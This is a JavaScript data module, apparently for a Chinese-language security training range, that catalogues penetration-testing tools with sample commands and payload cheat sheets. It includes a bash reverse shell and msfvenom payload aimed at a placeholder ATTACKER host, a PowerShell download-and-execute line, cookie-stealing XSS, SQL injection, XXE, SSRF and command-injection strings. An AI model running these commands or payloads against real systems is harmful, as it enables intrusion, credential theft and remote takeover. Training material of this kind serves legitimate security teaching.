'use strict';

const R = String.raw;

const TOOLS = [
  // 侦察与测绘
  {
    id: 'nmap',
    name: 'Nmap',
    category: '侦察与测绘',
    summary: '端口与服务识别、版本探测、NSE 脚本扫描。先于一切漏洞利用之前回答“目标暴露了什么”。',
    command: R`# 全端口 + 服务版本 + 默认脚本（授权目标）
nmap -sV -sC -p- --min-rate 2000 -Pn TARGET -oN nmap-full.txt

# 常见端口快速体检
nmap -sV -sC -Pn -p 21,22,25,53,80,443,445,3306,3389,6379,8080,8400,8401 TARGET

# 发现内网存活主机
nmap -sn 10.10.10.0/24 -oG alive.txt

# 用 NSE 检查 SMB 签名与常见漏洞
nmap -p445 --script smb-security-mode,smb2-security-mode,smb-vuln-* TARGET`,
    note: '靶场环境中 127.0.0.1:8400 是控制台、8401 是漏洞靶场服务，不要对它们做破坏性扫描。',
  },
  {
    id: 'subfinder-httpx',
    name: 'Subfinder + Httpx',
    category: '侦察与测绘',
    summary: '被动子域名枚举与存活探测的组合拳，适合拿到根域名后的第一步攻击面扩张。',
    command: R`subfinder -d DOMAIN -all -silent | tee subs.txt
httpx -l subs.txt -silent -sc -title -tech-detect -o live.txt

# 只看 200/401/403 且带标题的资产
httpx -l subs.txt -silent -mc 200,401,403 -title -sc`,
    note: '子域名枚举要遵守授权范围；不要把被动收集到的第三方域名当作测试目标。',
  },
  {
    id: 'ffuf',
    name: 'FFUF',
    category: '侦察与测绘',
    summary: '高速目录、参数、虚拟主机与值枚举工具，过滤器是它的灵魂。',
    command: R`# 目录枚举
ffuf -u http://TARGET/FUZZ -w WORDLIST -t 40 -rate 80 \
  -mc 200,204,301,302,403 -ac

# 过滤响应大小，排除软 404
ffuf -u http://TARGET/FUZZ -w WORDLIST -fs 1247

# 参数名枚举
ffuf -u 'http://TARGET/api?FUZZ=1' -w params.txt -fs 32

# 虚拟主机枚举
ffuf -u http://TARGET -H 'Host: FUZZ.DOMAIN' -w subs.txt -fs 218`,
    note: '控制速率与并发，避免把测试目标打成拒绝服务。',
  },
  {
    id: 'katana',
    name: 'Katana + GAU',
    category: '侦察与测绘',
    summary: '主动爬虫与历史 URL 收集，用于发现 JS 中的接口、隐藏参数与被遗忘的旧页面。',
    command: R`katana -u http://TARGET -js-crawl -d 3 -kf all -silent -o urls.txt
gau DOMAIN | anew urls.txt

# 从 JS 提取接口路径
cat urls.txt | grep -E '\.js($|\?)' | sort -u | while read u; do
  curl -s "$u" | grep -oE '(/api/[a-zA-Z0-9_/?=&.-]+)' 
done | sort -u`,
    note: '历史 URL 中常包含已下线但服务端仍可访问的接口。',
  },
  {
    id: 'nuclei',
    name: 'Nuclei',
    category: '侦察与测绘',
    summary: '基于模板的漏洞与配置扫描器，适合在手工测试前快速筛查已知问题。',
    command: R`nuclei -u http://TARGET -severity critical,high,medium -stats -o nuclei.txt

# 只跑暴露面板/CVE 模板
nuclei -u http://TARGET -tags cve,exposure,panel -rl 60`,
    note: '模板命中≠漏洞成立，结论必须人工复现；在靶场里可用它交叉验证自己的发现。',
  },
  {
    id: 'whatweb',
    name: 'WhatWeb',
    category: '侦察与测绘',
    summary: 'Web 指纹识别：框架、语言、CMS、中间件与常见组件。',
    command: R`whatweb -a 3 http://TARGET
whatweb -a 1 --log-brief=whatweb.txt http://TARGET`,
    note: '指纹只是线索：版本号需要进一步确认，不要只凭默认页面下结论。',
  },
  {
    id: 'gitleaks',
    name: 'Gitleaks + TruffleHog',
    category: '侦察与测绘',
    summary: '在源码仓库、构建产物与备份文件中发现硬编码密钥、令牌与凭证。',
    command: R`gitleaks detect --source ./repo --report-format json --report-path leaks.json
trufflehog filesystem ./public --only-verified

# 在本地靶场目录里做一次秘密扫描
trufflehog filesystem ./labs/target --no-update`,
    note: '发现密钥后先确认它还能用，再记录影响；真实项目要立即通知负责人轮换。',
  },

  // Web 测试
  {
    id: 'curl',
    name: 'curl',
    category: 'Web 测试',
    summary: 'HTTP 请求的瑞士军刀。保存 Cookie、改请求头、上传文件、跟随重定向都用它。',
    command: R`# 保存会话
curl -s -c /tmp/cookie.txt -d 'username=lin.xiao' -d 'password=welcome123' \
  http://127.0.0.1:8401/api/login

# 带 Cookie 访问
curl -s -b /tmp/cookie.txt http://127.0.0.1:8401/api/me

# JSON 请求
curl -s -H 'Content-Type: application/json' -d '{"name":"test"}' URL

# 保留路径中的 ..（路径归一化测试）
curl -s --path-as-is 'http://127.0.0.1:8401/gw/public/../admin/gateway-flag'

# 上传原始文件
curl -s -X POST -H 'Content-Type: image/png' --data-binary @file.html URL

# 只显示状态码与响应头
curl -s -o /dev/null -D - URL`,
    note: '在 Git Bash / WSL 中单引号最稳定；PowerShell 用户注意 curl 可能是 Invoke-WebRequest 的别名。',
  },
  {
    id: 'burp',
    name: 'Burp Suite',
    category: 'Web 测试',
    summary: '拦截代理与手工测试工作台：Proxy、Repeater、Intruder、Decoder、Comparer 是核心五件套。',
    command: R`# 典型配置
# 1. 代理监听 127.0.0.1:8080
# 2. 浏览器代理指向 127.0.0.1:8080，并导入 Burp CA 证书
# 3. Proxy → HTTP history 找到请求 → 右键 Send to Repeater
# 4. Repeater 中逐字段修改并观察响应差异
# 5. 需要批量枚举时使用 Intruder（Community 版限速）

# 让 curl 走 Burp 代理
curl -s -x http://127.0.0.1:8080 -k https://TARGET/`,
    note: '实验时把范围限定在 127.0.0.1:8401，避免误扫其他站点。',
  },
  {
    id: 'sqlmap',
    name: 'sqlmap',
    category: 'Web 测试',
    summary: 'SQL 注入自动化检测与利用。手工确认注入点后，用它节省枚举库表的时间。',
    command: R`# 基础探测
sqlmap -u 'http://TARGET/api/products?category=hardware' --batch --level=3 --risk=2 --random-agent

# 枚举数据库并导出表
sqlmap -u 'http://TARGET/api/products?category=hardware' --batch --dbs
sqlmap -u 'http://TARGET/api/products?category=hardware' --batch -D appdb --tables
sqlmap -u 'http://TARGET/api/products?category=hardware' --batch -D appdb -T users --dump

# 从 Burp 保存的请求文件读取
sqlmap -r request.txt --batch --technique=BEUST --threads=4`,
    note: '先手工理解注入上下文与 SQL 方言；--risk=3 可能触发数据破坏，靶场也不应默认使用。',
  },
  {
    id: 'commix',
    name: 'Commix',
    category: 'Web 测试',
    summary: '命令注入自动化工具，支持回显、盲注与带外检测。',
    command: R`commix -u 'http://TARGET/api/ops/ping?host=127.0.0.1' --batch
commix -u 'http://TARGET/api/ops/ping?host=127.0.0.1' --batch --os-cmd='whoami'`,
    note: '本次靶场的命令注入为回显型，手工注入更直观。',
  },
  {
    id: 'dalfox',
    name: 'Dalfox',
    category: 'Web 测试',
    summary: 'XSS 扫描与验证工具，能识别反射点、上下文与常见过滤绕过。',
    command: R`dalfox url 'http://TARGET/search?q=test' --skip-bav
dalfox file urls.txt --worker 4 --output xss.txt`,
    note: 'XSS 的最终证据必须在浏览器中看到脚本执行；扫描结果只是候选。',
  },

  // 认证与口令
  {
    id: 'jwt-tool',
    name: 'jwt_tool',
    category: '认证与口令',
    summary: 'JWT 解析、篡改、密钥爆破与算法攻击的一站式脚本。',
    command: R`# 查看令牌内容
python3 jwt_tool.py TOKEN

# 尝试 alg:none 等攻击
python3 jwt_tool.py TOKEN -X a

# 字典爆破 HMAC 密钥
python3 jwt_tool.py TOKEN -C -d rockyou.txt

# 用已知密钥重签并篡改角色
python3 jwt_tool.py TOKEN -S hs256 -k 'starport2024' -P role=admin`,
    note: '本题的 kid 路径穿越需要手动构造 header，参考 jwt-kid 关卡解法。',
  },
  {
    id: 'hashcat',
    name: 'Hashcat',
    category: '认证与口令',
    summary: 'GPU/CPU 口令恢复工具。Web 渗透中主要用 modes 16500 (JWT)、1000 (NTLM)、22000 (WPA)。',
    command: R`# JWT HS256 弱密钥
hashcat -m 16500 jwt.txt rockyou.txt

# NTLM
hashcat -m 1000 ntlm.txt rockyou.txt

# 展示已恢复结果
hashcat -m 16500 jwt.txt --show`,
    note: '只对授权获取的哈希进行离线破解。',
  },
  {
    id: 'hydra',
    name: 'Hydra',
    category: '认证与口令',
    summary: '在线口令爆破，支持 HTTP 表单、SSH、FTP、RDP 等协议。',
    command: R`# HTTP 表单爆破（失败关键字按实际页面调整）
hydra -l admin -P rockyou.txt TARGET http-post-form \
  '/login:username=^USER^&password=^PASS^:F=Invalid'

# SSH
hydra -l root -P rockyou.txt ssh://TARGET -t 4 -f`,
    note: '在线爆破会产生大量日志并可能锁定账号；仅在明确授权的靶场中低频使用。',
  },
  {
    id: 'john',
    name: 'John the Ripper',
    category: '认证与口令',
    summary: '通用口令恢复工具，适合在无 GPU 环境下处理 JWT、shadow、ZIP 等哈希。',
    command: R`# JWT
python3 jwt2john.py token.txt > jwt.hash
john jwt.hash --wordlist=rockyou.txt

# 查看结果
john --show jwt.hash`,
    note: '规则模式（--rules）能显著提高弱口令命中率。',
  },

  // 利用与后渗透
  {
    id: 'msfconsole',
    name: 'Metasploit Framework',
    category: '利用与后渗透',
    summary: '漏洞利用、载荷生成与会话管理框架。适合在验证 CVE 与域环境横向时使用。',
    command: R`msfconsole -q
msf6 > search type:exploit name:smb
msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 > show options
msf6 > set RHOSTS TARGET
msf6 > run

# 生成可执行载荷（仅用于授权的实验环境）
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=ATTACKER LPORT=4444 -f exe -o shell.exe`,
    note: 'Metasploit 的模块命中率有限，不要把它当作漏洞验证的替代品。',
  },
  {
    id: 'searchsploit',
    name: 'SearchSploit',
    category: '利用与后渗透',
    summary: 'Exploit-DB 的本地命令行检索工具，适合根据组件与版本号寻找公开 PoC。',
    command: R`searchsploit apache 2.4.49
searchsploit -w apache 2.4.49
searchsploit -m 50383   # 复制对应 PoC 到当前目录`,
    note: '公开 PoC 需要读懂并做无害化验证，不要直接对生产系统执行。',
  },
  {
    id: 'impacket',
    name: 'Impacket',
    category: '利用与后渗透',
    summary: 'Windows 协议与域渗透工具集：Kerberoasting、DCSync、SMB 执行、WMI 等。',
    command: R`# Kerberoasting
impacket-GetUserSPNs DOMAIN/user:pass -dc-ip DC -request

# 导出域哈希（需要足够权限）
impacket-secretsdump DOMAIN/user:pass@DC

# 远程执行 / 半交互 Shell
impacket-psexec DOMAIN/user:pass@TARGET
impacket-wmiexec DOMAIN/user:pass@TARGET`,
    note: '仅在授权的 AD 实验环境（如 GOAD）中使用。',
  },
  {
    id: 'netexec',
    name: 'NetExec (nxc)',
    category: '利用与后渗透',
    summary: 'CrackMapExec 的活跃继任者：SMB / LDAP / WinRM 批量枚举与凭据验证。',
    command: R`nxc smb TARGET -u user -p pass --shares
nxc smb TARGET -u user -p pass --sessions --loggedon-users
nxc ldap DC -u user -p pass --bloodhound -c All
nxc winrm TARGET -u user -p pass -x whoami`,
    note: '批量操作会快速产生大量日志，实验环境中也要控制范围。',
  },
  {
    id: 'bloodhound',
    name: 'BloodHound',
    category: '利用与后渗透',
    summary: '把 AD 权限关系变成图：谁对谁有 GenericAll、WriteDACL、ForceChangePassword，路径一目了然。',
    command: R`# 1. 启动 Neo4j
neo4j console

# 2. 用 BloodHound.py 或 SharpHound 采集数据
bloodhound-python -u user -p pass -d DOMAIN -ns DC --zip -c All

# 3. 打开 BloodHound 导入 zip
# 4. 从 Owned 用户出发查询 Shortest Paths to Domain Admins`,
    note: '路径上的每条边都代表一种可验证的权限关系；记得逐条验证，而不是盲信图谱。',
  },
  {
    id: 'certipy',
    name: 'Certipy',
    category: '利用与后渗透',
    summary: 'AD CS（证书服务）枚举与利用：ESC1–ESC8 等证书模板错误可导致域提权或中继。',
    command: R`certipy find -u user@domain -p pass -dc-ip DC -vulnerable -stdout
certipy req -u user@domain -p pass -ca CA-NAME -template TEMPLATE -upn administrator@domain -dc-ip DC
certipy auth -pfx administrator.pfx -dc-ip DC`,
    note: '证书模板错误是域内提权的常见路径，适合与 BloodHound 图谱结合使用。',
  },
  {
    id: 'evil-winrm',
    name: 'Evil-WinRM',
    category: '利用与后渗透',
    summary: '通过 WinRM 获取交互式 PowerShell 会话，域渗透中最常用的落地方式之一。',
    command: R`evil-winrm -i TARGET -u user -p 'password'
evil-winrm -i TARGET -u user -H NTLM_HASH

# 在会话中加载 PowerShell 脚本
IEX (New-Object Net.WebClient).DownloadString('http://ATTACKER/script.ps1')`,
    note: '需要目标开启 WinRM（5985/5986）且账号具备远程管理权限。',
  },
  {
    id: 'chisel',
    name: 'Chisel + Ligolo-ng',
    category: '利用与后渗透',
    summary: '内网穿透与 SOCKS 代理，把隔离网段通过已控制主机暴露给攻击机。',
    command: R`# Chisel：服务端在攻击机，客户端在被控主机
chisel server -p 8080 --reverse
chisel client ATTACKER:8080 R:socks

# 配合 proxychains
proxychains4 -q nmap -sT -Pn -p 445,3389 INTERNAL

# Ligolo-ng 更适合多网段与高性能场景：agent 在目标，proxy 在攻击机
./proxy -selfcert
./agent -connect ATTACKER:11601 -ignore-cert`,
    note: '隧道让流量进入内网，也会带来被发现的风险；记录每一跳并控制扫描速率。',
  },
  {
    id: 'netcat',
    name: 'Netcat / Socat',
    category: '利用与后渗透',
    summary: '网络调试与数据传输的基础工具：监听、连接、反弹 Shell（仅授权环境）。',
    command: R`# 监听
nc -lvnp 4444

# 文件传输
nc -lvnp 9000 > received.bin
nc TARGET 9000 < local.bin

# 在授权实验环境中验证反弹连接
# 目标（Linux）：bash -i >& /dev/tcp/ATTACKER/4444 0>&1
# 攻击机：nc -lvnp 4444`,
    note: '反弹 Shell 属于高风险技术，仅在完全隔离的授权实验网络中使用。',
  },

  // 移动与逆向
  {
    id: 'apktool',
    name: 'apktool',
    category: '移动与逆向',
    summary: '解包与重打包 APK，还原 AndroidManifest、资源与 smali 代码。',
    command: R`apktool d app.apk -o app-out
# 查看 Manifest 中的 exported 组件
grep -n 'exported="true"' app-out/AndroidManifest.xml

# 修改 smali 后重打包并签名
apktool b app-out -o patched.apk
apksigner sign --ks debug.keystore patched.apk`,
    note: '重打包会改变签名，仅用于授权的实验 APK。',
  },
  {
    id: 'jadx',
    name: 'JADX',
    category: '移动与逆向',
    summary: '将 DEX 反编译为可读的 Java 代码，快速定位鉴权、加密与网络请求逻辑。',
    command: R`jadx-gui app.apk
jadx -d out/ app.apk
# 搜索硬编码密钥、URL 与证书固定
grep -rn 'https://\|api_key\|setCertificatePinner\|TrustManager' out/sources | head -50`,
    note: '反编译结果可能有混淆；结合动态 Hook 验证静态结论。',
  },
  {
    id: 'frida',
    name: 'Frida + Objection',
    category: '移动与逆向',
    summary: '运行时 Hook 框架，用于观察与修改方法参数、绕过证书固定与 root 检测。',
    command: R`# 列出应用进程
frida-ps -Uai

# 注入脚本
frida -U -f com.example.app -l hook.js --no-pause

# Objection 快速绕过（仅授权测试）
objection -g com.example.app explore
android sslpinning disable

# adb 查看日志与存储
adb logcat | grep -i 'token\|password'
adb shell run-as com.example.app ls -la shared_prefs`,
    note: '高版本 Android 对注入与代理的限制更多；实验前确认模拟器镜像与 root 状态。',
  },
  {
    id: 'mobsf',
    name: 'MobSF',
    category: '移动与逆向',
    summary: '移动应用安全分析框架，自动完成静态与动态基础检查并生成报告草稿。',
    command: R`docker run -it --rm -p 8000:8000 opensecurity/mobile-security-framework-mobsf:latest
# 打开 http://127.0.0.1:8000 上传 APK / IPA
# 静态分析：Manifest、权限、证书、硬编码、组件暴露
# 动态分析：需配合 Android 模拟器`,
    note: '自动化报告只作为起点，关键发现必须人工验证。',
  },

  // 云原生与容器
  {
    id: 'docker',
    name: 'Docker',
    category: '云原生与容器',
    summary: '容器构建、运行与镜像检查。也是本地搭建扩展靶场的基础。',
    command: R`# 启动扩展靶场（Juice Shop / DVWA / WebGoat）
docker compose -f docker-compose.external.yml --profile external up -d

# 查看镜像历史与疑似密钥
docker history --no-trunc IMAGE
docker save IMAGE -o image.tar && tar -xf image.tar

# 进入容器排查（授权实验环境）
docker exec -it CONTAINER sh`,
    note: '挂载 docker.sock、特权模式与宿主机网络都是高风险配置，应重点检查。',
  },
  {
    id: 'kubectl',
    name: 'kubectl + Kube-hunter',
    category: '云原生与容器',
    summary: 'Kubernetes 配置审计与攻击面发现：权限、Secret、ServiceAccount 与工作负载。',
    command: R`kubectl get pods,svc,secrets -A
kubectl auth can-i --list
kubectl get pod POD -o yaml | grep -n 'serviceAccount\|securityContext\|hostPath'
kubectl exec -it POD -- sh

# 外部视角的集群探测（仅实验集群）
kube-hunter --remote CLUSTER_IP`,
    note: '默认 ServiceAccount 权限过大、挂载 hostPath、特权容器是最常见的集群风险。',
  },
  {
    id: 'trivy',
    name: 'Trivy',
    category: '云原生与容器',
    summary: '容器镜像、文件系统、配置与密钥的多合一扫描器，适合供应链安全入门。',
    command: R`trivy image IMAGE
trivy fs --scanners vuln,secret,misconfig ./project
trivy config ./k8s
trivy k8s --report summary cluster`,
    note: '扫描结果需要结合运行时可达性判断优先级。',
  },

  // Payload 速查
  {
    id: 'payload-xss',
    name: 'XSS Payload 速查',
    category: 'Payload 速查',
    summary: '反射型、存储型与 DOM 场景的常用验证载荷。先在无害的 alert/console 层面验证，再构造取证载荷。',
    command: R`<script>alert(document.domain)</script>
<img src=x onerror=alert(document.cookie)>
<svg/onload=alert(1)>
"><img src=x onerror=alert(1)>
<iframe srcdoc="<script>alert(parent.document.domain)</script>">

# 靶场取证载荷（把 Cookie 发送到收件箱）
<img src=x onerror="fetch('/api/xss/exfil?d='+encodeURIComponent(document.cookie))">`,
    note: '真实项目中避免触发弹窗骚扰用户；靶场里也建议使用取证载荷而不是仅 alert。',
  },
  {
    id: 'payload-sqli',
    name: 'SQL 注入 Payload 速查',
    category: 'Payload 速查',
    summary: '从探测、登录绕过到 UNION 的四步常用载荷。',
    command: R`'                       # 触发语法错误，观察是否回显
' AND '1'='1            # 真条件
' AND '1'='2            # 假条件
admin' --              # 登录绕过（注释密码）
' ORDER BY 4 --         # 判断列数
' UNION SELECT 1,2,3,4 --   # 列数匹配后回显位
' AND substr((SELECT value FROM secrets WHERE name='blind_flag'),1,1)='F' --   # 布尔盲注`,
    note: '不同数据库的注释符、字符串拼接与系统表不同；先识别方言。',
  },
  {
    id: 'payload-ssti',
    name: 'SSTI Payload 速查',
    category: 'Payload 速查',
    summary: '常见模板引擎的探测与利用表达式（仅限授权环境）。',
    command: R`{{7*7}}                      # Jinja2 / Twig / 通用探测
${7*7}                       # Freemarker / JSP EL
<%= 7*7 %>                   # ERB
#{7*7}                       # Ruby / Thymeleaf 片段

# 靶场上下文读取
{{secrets.sstiFlag}}`,
    note: '真实环境中不同引擎的利用链差异很大；确认引擎与版本后选择对应 PoC。',
  },
  {
    id: 'payload-xxe',
    name: 'XXE Payload 速查',
    category: 'Payload 速查',
    summary: '外部实体读取文件与 OOB 探测的基本结构。',
    command: R`<?xml version="1.0"?>
<!DOCTYPE data [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<data>&xxe;</data>

# 靶场虚拟路径
<!DOCTYPE data [<!ENTITY xxe SYSTEM "file:///lab-secret/xxe-flag.txt">]>
<import><note>&xxe;</note></import>`,
    note: '若实体被回显，属于回显型 XXE；否则可尝试外部 DTD 做 OOB 外带。',
  },
  {
    id: 'payload-ssrf',
    name: 'SSRF Payload 速查',
    category: 'Payload 速查',
    summary: '内网地址、协议与云元数据的目标清单。',
    command: R`http://127.0.0.1:8401/internal/ops/flag
http://127.0.0.1:8401/internal/cloud/meta
http://169.254.169.254/latest/meta-data/            # AWS EC2（若目标在云上）
http://metadata.google.internal/computeMetadata/v1/ # GCP（需 Metadata-Flavor）
http://127.0.0.1:6379/                              # Redis（可能需 gopher）
file:///etc/passwd
gopher://127.0.0.1:6379/_INFO`,
    note: 'SSRF 的利用高度依赖目标网络位置；先确认回显、盲打与外带能力。',
  },
  {
    id: 'payload-others',
    name: '命令注入 / 路径穿越速查',
    category: 'Payload 速查',
    summary: '分隔符、绕过与常见敏感文件路径。',
    command: R`; id
| id
&& id
& id
$(id)
\`id\`

# 靶场命令注入
127.0.0.1 & type labs\target\lab-secret\cmd-flag.txt     # Windows
127.0.0.1; cat labs/target/lab-secret/cmd-flag.txt      # Linux

# 路径穿越
../../../../etc/passwd
..%2f..%2f..%2fetc%2fpasswd
..%252f..%252f..%252fetc%252fpasswd
....//....//etc/passwd`,
    note: '不同系统与中间件的解码次数不同，路径穿越时注意编码层数。',
  },
];

const TOOL_CATEGORIES = ['全部', '侦察与测绘', 'Web 测试', '认证与口令', '利用与后渗透', '移动与逆向', '云原生与容器', 'Payload 速查'];

module.exports = { TOOLS, TOOL_CATEGORIES };
